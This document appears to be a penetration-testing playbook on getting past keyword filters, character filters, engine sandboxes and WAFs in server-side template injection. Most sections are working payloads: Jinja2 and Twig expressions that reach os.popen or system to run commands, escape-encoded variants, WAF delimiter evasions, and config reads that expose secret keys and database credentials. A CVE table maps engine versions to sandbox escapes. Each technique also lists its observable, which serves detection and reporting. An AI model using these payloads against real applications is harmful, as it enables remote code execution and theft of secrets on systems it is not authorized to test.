# SSTI Bypass Playbook — `godmode-ssti`

Each technique is paired with the **defense it defeats** and the **observable it leaves**. Authorized testing only. Three defense classes stand in the way: **input filters** (keyword/char blocks), the **engine sandbox**, and the **WAF**. Identify which one is blocking you before crafting.

---

## 1. Keyword filters (`os`, `system`, `popen`, `class`, `import` blocked)

**Defeats string/regex keyword matches.**

```python
# string concatenation / interpolation builds the forbidden word at runtime
{% set a='po'~'pen' %}{{ cycler.__init__.__globals__.os[a]('id').read() }}   # Jinja2 ~ concat
{{ cycler.__init__.__globals__['o'+'s'] }}
# attribute/item access instead of dotted keywords
{{ request['application']['__globals__']['__builtins__']['__import__']('os')['popen']('id')['read']() }}
# |attr filter to reach a dunder without writing it as .__x__
{{ ()|attr('__class__')|attr('__base__')|attr('__subclasses__')() }}
# reverse / char-array rebuild
{{ 'metsys'[::-1] }}                                   # 'system'
{{ request.args.c }}  with ?c=os.popen(...)            # pull the keyword from a separate param
```
Twig when `system`/`exec` are blocked as direct calls:
```php
{{ ['id']|filter('system') }}    {{ ['id']|map('system')|join }}
{{ _self.env.registerUndefinedFilterCallback('system') }}{{ _self.env.getFilter('id') }}
```

**Observable:** `~`/`+` concatenation of short strings, `|attr`, bracket-heavy expressions, reversed strings in user fields.

---

## 2. Character filters (dots / quotes / underscores blocked)

**Defeats char blocklists.**

```python
# hex/unicode-escaped dunders (no literal underscore/dot)
{{ ()|attr('\x5f\x5fclass\x5f\x5f') }}                 # __class__
{{ ''['\x5f\x5fclass\x5f\x5f'] }}
# item access replaces the dot entirely
{{ request['application']['__globals__'] }}
# build the string from chars when quotes are limited
{{ cycler.__init__.__globals__[request.args.a] }}      # a=os via query param (no quotes in template)
# Jinja2 without quotes at all: use request.args / dict(...)|join
{{ dict(po=x,pen=x)|join }}                             # -> 'popen'
```

**Observable:** `\x5f` sequences, `['...']` indexing where dotted access is normal, values pulled from query/body params.

---

## 3. Engine sandbox escapes

**Defeats a restricted/sandboxed rendering environment.** Sandboxes are defense-in-depth, not a guarantee — these are the current escapes (all "upgrade the engine" fixes):

| Engine / sandbox | Escape |
|---|---|
| Jinja2 `SandboxedEnvironment` < 3.1.6 | `|attr('format')` reaches `str.format`, which can call arbitrary methods (**CVE-2025-27516**) |
| Jinja2 < 3.1.5 | attacker controls template **content + filename** → arbitrary Python at compile (**CVE-2024-56201**) |
| Jinja2 (general) | `|format`/`format_map` data disclosure of restricted attributes; `str.format` gadget to walk the object graph |
| Jinjava < 2.8.1 | sandbox bypass instantiates arbitrary Java classes → RCE (**CVE-2025-59340**) |
| Jinjava 2.8.0–2.8.2 | sandbox bypass → arbitrary file read (**CVE-2026-25526**, fixed 2.8.3) |
| Twig sandbox | policy bypass via allowed filters/functions reaching `system`/`map`/`filter`; Grav **CVE-2025-66294**; Mautic renders Twig unsandboxed **CVE-2026-9558** |
| Freemarker resolver | when `Execute`/`new` are blocked, reach classes via `?api`, `ObjectConstructor`, or `TemplateClassResolver` gaps |
| Velocity | introspection via `.class.forName` chains survives many restriction configs |

Workflow: fingerprint the engine **version** → map to the escape above → confirm with `id`/callback → report "patch to current".

**Observable:** `|attr('format')`/`str.format` patterns; template engine exceptions; the app rendering a user-controlled **template name/path**, not just content.

---

## 4. Output-encoding only (no RCE reachable, but data leaks)

When the engine blocks method calls but still evaluates expressions, the finding is **information disclosure**:

```python
{{ config }}  {{ settings }}                           # SECRET_KEY, DB creds, API keys
{{ self }}  {{ request.environ }}
```
Error-based leakage: a malformed expression surfaces engine internals/config in the error page. Capture (redacted) — config read is itself high-impact.

---

## 5. WAF signature evasion (`{{`, `${`, `<%` blocked)

```text
# alternate/less-common delimiters the app still accepts
{%print(7*7)%}          {{'7'*7}}          #{7*7}          *{7*7}
# whitespace/newline inside the braces
{{  7 * 7  }}           ${ 7 * 7 }
# URL/HTML entity encoding of the delimiters where the app decodes before rendering
%7B%7B7*7%7D%7D         &#123;&#123;7*7&#125;&#125;
# split across parameter pollution: open in one param, close in another (if concatenated)
# unicode homoglyph braces where the parser normalizes them
```

**Observable:** template metacharacters in user fields, encoded brace sequences, engine syntax split across inputs.

---

## 6. CSTI vs SSTI confusion (avoid a false bypass claim)

`{{7*7}}=49` can be **client-side** (Angular/Vue → `godmode-xss`). Before declaring an SSTI bypass, confirm the expression evaluates **server-side** (visible in a no-JS response, an email, or a PDF). A "sandbox bypass" that only runs in the browser is XSS, not SSTI.

---

## Detection note (for the report)
Tells: template metacharacters (`{{`,`}}`,`${`,`<%`,`#{`,`?new()`,`__class__`,`__globals__`,`T(java...)`) in user fields; `|attr`/`str.format`/hex-escaped dunders; engine exceptions (`jinja2.exceptions`, `freemarker.core`, `Twig\Error`) from user input; the web/app process spawning shells (`sh -c id`, `ProcessBuilder`); outbound DNS/HTTP from the app host (blind). The bypass reaching RCE despite a sandbox **is** the finding — name the sandbox/version it defeated.
